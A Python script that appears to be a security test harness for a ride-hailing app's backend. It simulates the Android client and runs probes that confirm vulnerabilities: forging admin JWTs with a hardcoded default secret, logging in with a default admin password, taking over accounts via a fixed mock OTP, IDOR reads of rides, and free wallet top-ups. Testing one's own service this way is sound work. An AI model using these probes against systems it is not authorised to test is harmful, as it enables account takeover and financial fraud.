#!/usr/bin/env python3
"""
Dynamic simulation of HerRide Android client API flows + vulnerability probes.

Simulates the Expo/React Native Android app talking to the FastAPI backend
(User-Agent mimicking Expo Android), exercising auth → register → book → ride
lifecycle, then confirming critical findings from static analysis.
"""

from __future__ import annotations

import base64
import json
import os
import sys
import time
import uuid
from dataclasses import dataclass, asdict
from datetime import datetime, timezone, timedelta
from pathlib import Path
from typing import Any, Optional

import jwt
import requests

BASE = os.environ.get("EXPO_PUBLIC_BACKEND_URL", "http://127.0.0.1:8000").rstrip("/")
API = f"{BASE}/api"
ARTIFACTS = Path(__file__).resolve().parent / "artifacts"
ARTIFACTS.mkdir(parents=True, exist_ok=True)

# Mimic Expo Android fetch UA
ANDROID_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json",
    "User-Agent": "okhttp/4.12.0 Expo/54.0.0 Android/14 HerRide/1.0.0",
    "X-Platform": "android",
}

# Minimal valid-looking JPEG header + padding for MIN_IMAGE_B64 guard bypass in fake mode
# face_verify MIN_IMAGE_B64 = 2000; fake mode still checks length
FAKE_SELFIE = base64.b64encode(b"\xff\xd8\xff\xe0" + os.urandom(3000)).decode()


@dataclass
class StepResult:
    name: str
    ok: bool
    detail: Any
    status_code: Optional[int] = None
    elapsed_ms: Optional[int] = None


RESULTS: list[StepResult] = []


def record(name: str, ok: bool, detail: Any, status_code: Optional[int] = None, elapsed_ms: Optional[int] = None):
    r = StepResult(name, ok, detail, status_code, elapsed_ms)
    RESULTS.append(r)
    mark = "PASS" if ok else "FAIL"
    print(f"[{mark}] {name}: {detail if isinstance(detail, str) else json.dumps(detail, default=str)[:240]}")
    return r


def req(method: str, path: str, token: Optional[str] = None, **kwargs) -> requests.Response:
    headers = dict(ANDROID_HEADERS)
    if token:
        headers["Authorization"] = f"Bearer {token}"
    extra = kwargs.pop("headers", None) or {}
    headers.update(extra)
    url = path if path.startswith("http") else f"{API}{path}"
    return requests.request(method, url, headers=headers, timeout=30, **kwargs)


def main() -> int:
    started = time.time()
    print(f"=== HerRide Android Dynamic Simulation ===")
    print(f"Target: {BASE}")
    print(f"Time:   {datetime.now(timezone.utc).isoformat()}")
    print()

    # Health / openapi
    t0 = time.time()
    try:
        r = requests.get(f"{BASE}/docs", timeout=10)
        record("android_env.backend_reachable", r.status_code == 200, f"/docs -> {r.status_code}", r.status_code, int((time.time()-t0)*1000))
    except Exception as e:
        record("android_env.backend_reachable", False, str(e))
        _write_report(started)
        return 1

    phone_c = f"+9199{uuid.uuid4().hex[:8]}"
    phone_r = f"+9198{uuid.uuid4().hex[:8]}"
    phone_attacker = f"+9197{uuid.uuid4().hex[:8]}"

    # --- Auth flow (Android client) ---
    r = req("POST", "/auth/send-otp", json={"phone": phone_c})
    body = r.json()
    record(
        "auth.send_otp_returns_dev_otp",
        r.status_code == 200 and body.get("mode") == "mock" and body.get("dev_otp") == "123456",
        body,
        r.status_code,
    )

    r = req("POST", "/auth/verify-otp", json={"phone": phone_c, "otp": "123456"})
    body = r.json()
    record("auth.verify_mock_otp", r.status_code == 200 and body.get("phone_verified") is True, body, r.status_code)

    # Register customer with fake face bypass
    reg_c = {
        "phone": phone_c,
        "otp": "123456",
        "name": "Sim Priya",
        "role": "customer",
        "selfie_base64": FAKE_SELFIE,
    }
    r = req("POST", "/auth/register", json=reg_c)
    body = r.json()
    cust_ok = r.status_code == 200 and "token" in body
    cust_token = body.get("token") if cust_ok else None
    cust_id = body.get("user", {}).get("id") if cust_ok else None
    record("auth.register_customer_android", cust_ok, {"user_id": cust_id, "status": r.status_code, "detail": body if not cust_ok else "ok"}, r.status_code)

    # Register rider
    r = req("POST", "/auth/send-otp", json={"phone": phone_r})
    reg_r = {
        "phone": phone_r,
        "otp": "123456",
        "name": "Sim Anjali",
        "role": "rider",
        "selfie_base64": FAKE_SELFIE,
        "gov_id_base64": "AAAA",
        "license_base64": "BBBB",
        "bike_doc_base64": "CCCC",
        "police_verified": True,
    }
    r = req("POST", "/auth/register", json=reg_r)
    body = r.json()
    rider_ok = r.status_code == 200 and "token" in body
    rider_token = body.get("token") if rider_ok else None
    rider_id = body.get("user", {}).get("id") if rider_ok else None
    kyc = body.get("user", {}).get("rider", {}).get("verifications", {}) if rider_ok else {}
    record(
        "auth.register_rider_mock_kyc",
        rider_ok and kyc.get("police", {}).get("verified") is True,
        {"user_id": rider_id, "verifications": kyc},
        r.status_code,
    )

    # --- Vulnerability probes ---
    if cust_token:
        # Free wallet topup
        before = req("GET", "/wallet", token=cust_token).json()
        bal0 = before["wallet"]["balance"]
        r = req("POST", "/wallet/topup", token=cust_token, json={"amount": 99999})
        after = req("GET", "/wallet", token=cust_token).json()
        bal1 = after["wallet"]["balance"]
        record(
            "vuln.wallet_topup_unrestricted",
            r.status_code == 200 and bal1 >= bal0 + 99999,
            {"before": bal0, "after": bal1, "delta": bal1 - bal0},
            r.status_code,
        )

    # JWT forgery with default secret
    forged = jwt.encode(
        {
            "sub": "forged-admin-id",
            "role": "admin",
            "exp": datetime.now(timezone.utc) + timedelta(days=1),
            "iat": datetime.now(timezone.utc),
        },
        "herride-dev-secret-change-in-prod",
        algorithm="HS256",
    )
    # Admin login with default password
    r = req("POST", "/admin/login", json={"email": "admin@herride.app", "password": "HerRide@2026!"})
    admin_body = r.json() if r.headers.get("content-type", "").startswith("application/json") else {}
    admin_token = admin_body.get("token")
    record(
        "vuln.default_admin_password",
        r.status_code == 200 and bool(admin_token),
        {"status": r.status_code, "has_token": bool(admin_token)},
        r.status_code,
    )

    if admin_token:
        r = req("GET", "/admin/stats", token=admin_token)
        record("admin.stats_with_default_creds", r.status_code == 200, r.json() if r.status_code == 200 else r.text, r.status_code)

    # Forged JWT — decode acceptance depends on whether user exists; probe admin endpoint which checks role from token then user
    r = req("GET", "/admin/stats", token=forged)
    # Expect 401 User not found (token signature accepted!) OR 200 if somehow exists
    # Signature acceptance is proven if we don't get Invalid token
    detail = r.json() if r.headers.get("content-type", "").startswith("application/json") else r.text
    sig_accepted = r.status_code != 401 or (isinstance(detail, dict) and detail.get("detail") != "Invalid token")
    # More precise: Invalid token = signature fail; User not found = signature OK
    detail_str = detail.get("detail") if isinstance(detail, dict) else str(detail)
    record(
        "vuln.jwt_default_secret_accepted",
        detail_str == "User not found" or r.status_code == 200,
        {"status": r.status_code, "detail": detail_str, "forged_token_prefix": forged[:24]},
        r.status_code,
    )

    # Account takeover: register attacker then login as customer via mock OTP without owning phone
    # (simulate existing-user login with 123456)
    if cust_token:
        r = req("POST", "/auth/verify-otp", json={"phone": phone_c, "otp": "123456"})
        body = r.json()
        record(
            "vuln.mock_otp_account_takeover",
            r.status_code == 200 and body.get("exists") is True and bool(body.get("token")),
            {"exists": body.get("exists"), "got_token": bool(body.get("token"))},
            r.status_code,
        )

    # --- Full ride lifecycle (Android customer + rider) ---
    ride_id = None
    if cust_token and rider_token:
        est = req(
            "POST",
            "/rides/estimate",
            token=cust_token,
            json={
                "pickup": {"lat": 12.9716, "lng": 77.5946, "address": "MG Road"},
                "drop": {"lat": 12.9352, "lng": 77.6245, "address": "Koramangala"},
                "vehicle": "moto",
            },
        )
        record("rides.estimate", est.status_code == 200, est.json() if est.status_code == 200 else est.text, est.status_code)

        book = req(
            "POST",
            "/rides/book",
            token=cust_token,
            json={
                "pickup": {"lat": 12.9716, "lng": 77.5946, "address": "MG Road"},
                "drop": {"lat": 12.9352, "lng": 77.6245, "address": "Koramangala"},
                "vehicle": "moto",
            },
        )
        book_body = book.json() if book.status_code == 200 else {}
        ride_id = book_body.get("id")
        trip_otp = book_body.get("otp")
        record("rides.book", book.status_code == 200 and bool(ride_id), {"ride_id": ride_id, "otp": trip_otp, "fare": book_body.get("fare")}, book.status_code)

        # Rider online + pending
        req("POST", "/riders/status", token=rider_token, json={"online": True, "location": {"lat": 12.97, "lng": 77.59}})
        pending = req("GET", "/rides/pending", token=rider_token)
        pending_body = pending.json() if pending.status_code == 200 else []
        pending_has_otp = any(p.get("id") == ride_id and p.get("otp") for p in pending_body)
        record(
            "vuln.pending_rides_leak_otp",
            pending.status_code == 200 and pending_has_otp,
            {"count": len(pending_body), "otp_visible_to_all_riders": pending_has_otp},
            pending.status_code,
        )

        acc = req("POST", f"/rides/{ride_id}/accept", token=rider_token)
        record("rides.accept", acc.status_code == 200 and acc.json().get("status") == "accepted", acc.json() if acc.status_code == 200 else acc.text, acc.status_code)

        # Start WITHOUT providing trip OTP
        start = req("POST", f"/rides/{ride_id}/start", token=rider_token)
        record(
            "vuln.start_without_trip_otp",
            start.status_code == 200 and start.json().get("status") == "in_progress",
            {"status": start.json().get("status") if start.status_code == 200 else start.text, "trip_otp_was": trip_otp},
            start.status_code,
        )

        # IDOR: attacker registers and reads ride
        req("POST", "/auth/send-otp", json={"phone": phone_attacker})
        att = req(
            "POST",
            "/auth/register",
            json={
                "phone": phone_attacker,
                "otp": "123456",
                "name": "Sim Attacker",
                "role": "customer",
                "selfie_base64": FAKE_SELFIE,
            },
        )
        att_token = att.json().get("token") if att.status_code == 200 else None
        if att_token and ride_id:
            idor = req("GET", f"/rides/{ride_id}", token=att_token)
            idor_body = idor.json() if idor.status_code == 200 else {}
            record(
                "vuln.ride_idor_any_auth_user",
                idor.status_code == 200 and idor_body.get("id") == ride_id and "otp" in idor_body,
                {"status": idor.status_code, "otp_leaked": idor_body.get("otp"), "customer_name": idor_body.get("customer_name")},
                idor.status_code,
            )

        # Complete once
        w_before = req("GET", "/wallet", token=rider_token).json()["wallet"]["balance"]
        comp1 = req("POST", f"/rides/{ride_id}/complete", token=rider_token)
        w_mid = req("GET", "/wallet", token=rider_token).json()["wallet"]["balance"]
        # Complete again (idempotency fail)
        comp2 = req("POST", f"/rides/{ride_id}/complete", token=rider_token)
        w_after = req("GET", "/wallet", token=rider_token).json()["wallet"]["balance"]
        double = w_after > w_mid
        record(
            "vuln.complete_not_idempotent",
            comp1.status_code == 200 and comp2.status_code == 200 and double,
            {"rider_bal_before": w_before, "after_first": w_mid, "after_second": w_after, "double_credit": double},
            comp2.status_code,
        )

        # SOS from Android
        sos = req(
            "POST",
            "/sos",
            token=cust_token,
            json={"ride_id": ride_id, "location": {"lat": 12.97, "lng": 77.59}, "message": "Android sim SOS"},
        )
        record("sos.create", sos.status_code == 200, sos.json() if sos.status_code == 200 else sos.text, sos.status_code)

    # Unauthenticated face endpoint reachable
    face = req("POST", "/verify/face", json={"selfie_base64": FAKE_SELFIE})
    record(
        "vuln.face_verify_unauthenticated",
        face.status_code in (200, 400),  # reachable without auth
        {"status": face.status_code, "body": face.json() if face.headers.get("content-type", "").startswith("application/json") else face.text[:200]},
        face.status_code,
    )

    # CORS probe
    cors = requests.options(
        f"{API}/auth/send-otp",
        headers={
            "Origin": "https://evil.example",
            "Access-Control-Request-Method": "POST",
            "Access-Control-Request-Headers": "content-type,authorization",
        },
        timeout=10,
    )
    acao = cors.headers.get("access-control-allow-origin")
    acac = cors.headers.get("access-control-allow-credentials")
    record(
        "vuln.cors_wildcard",
        acao in ("*", "https://evil.example"),
        {"allow_origin": acao, "allow_credentials": acac, "status": cors.status_code},
        cors.status_code,
    )

    report = _write_report(started)
    print()
    print(f"Report written: {report}")
    fails = [r for r in RESULTS if not r.ok]
    # For vuln probes, ok=True means vulnerability CONFIRMED (expected for this report)
    print(f"Steps: {len(RESULTS)} | confirmed/passed assertions: {len(RESULTS)-len(fails)} | unmet: {len(fails)}")
    return 0 if not fails else 2


def _write_report(started: float) -> Path:
    out = {
        "title": "HerRide Android Dynamic Simulation Results",
        "target": BASE,
        "platform_simulation": {
            "client": "Expo React Native Android (API-level simulation)",
            "user_agent": ANDROID_HEADERS["User-Agent"],
            "note": "Full AVD/emulator execution requires Android SDK + KVM; this harness simulates the Android app's HTTP client behavior and lifecycle against a live backend.",
        },
        "started_at": datetime.fromtimestamp(started, timezone.utc).isoformat(),
        "finished_at": datetime.now(timezone.utc).isoformat(),
        "elapsed_sec": round(time.time() - started, 2),
        "steps": [asdict(r) for r in RESULTS],
        "summary": {
            "total": len(RESULTS),
            "passed": sum(1 for r in RESULTS if r.ok),
            "failed": sum(1 for r in RESULTS if not r.ok),
        },
    }
    path = ARTIFACTS / "dynamic_simulation_results.json"
    path.write_text(json.dumps(out, indent=2))

    md = ARTIFACTS / "DYNAMIC_SIMULATION_REPORT.md"
    lines = [
        "# HerRide — Dynamic Simulation Report (Android client)",
        "",
        f"**Target:** `{BASE}`",
        f"**Client simulation:** Expo Android (`{ANDROID_HEADERS['User-Agent']}`)",
        f"**Elapsed:** {out['elapsed_sec']}s",
        "",
        "## Environment note",
        "",
        out["platform_simulation"]["note"],
        "",
        "## Results",
        "",
        "| Step | Result | Detail |",
        "|------|--------|--------|",
    ]
    for r in RESULTS:
        detail = r.detail if isinstance(r.detail, str) else json.dumps(r.detail, default=str)
        detail = detail.replace("|", "\\|")[:180]
        lines.append(f"| `{r.name}` | {'PASS' if r.ok else 'FAIL'} | {detail} |")
    lines += [
        "",
        "## Interpretation",
        "",
        "- Steps prefixed with `vuln.` are **vulnerability confirmations**: PASS means the issue was reproduced dynamically.",
        "- Steps prefixed with `auth.` / `rides.` / `sos.` / `admin.` validate the Android client happy-path against the backend.",
        "",
        f"Machine-readable output: `{path.name}`",
        "",
    ]
    md.write_text("\n".join(lines))
    return md


if __name__ == "__main__":
    sys.exit(main())
